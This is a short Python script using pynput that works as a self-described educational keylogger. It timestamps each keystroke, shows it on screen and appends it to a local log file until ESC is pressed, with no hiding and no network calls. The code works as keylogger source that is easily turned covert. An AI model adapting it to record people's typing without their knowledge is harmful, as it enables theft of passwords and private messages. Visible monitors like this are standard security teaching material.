"""
Educational Keystroke Monitoring System
----------------------------------------
This program only records keys while the program is running
and prints everything on the screen so the user is fully aware.
It is for cybersecurity learning and demonstration only.
"""

from pynput import keyboard
import datetime
import os

# Ensure logs folder exists
os.makedirs("logs", exist_ok=True)

LOG_FILE = "logs/key_log.txt"

def write_to_file(text):
    with open(LOG_FILE, "a") as f:
        f.write(text)

def on_press(key):
    try:
        key_str = f"{key.char}"
    except:
        key_str = f"[{key}]"

    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    log_entry = f"{timestamp} -> {key_str}\n"

    print(log_entry.strip())
    write_to_file(log_entry)

def on_release(key):
    if key == keyboard.Key.esc:
        print("\nMonitoring stopped by user.")
        return False

print("=== Educational Keystroke Monitor ===")
print("• Keys will be recorded ONLY while this program runs.")
print("• Everything is displayed on screen (no hidden logging).")
print("• Press ESC to stop.\n")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
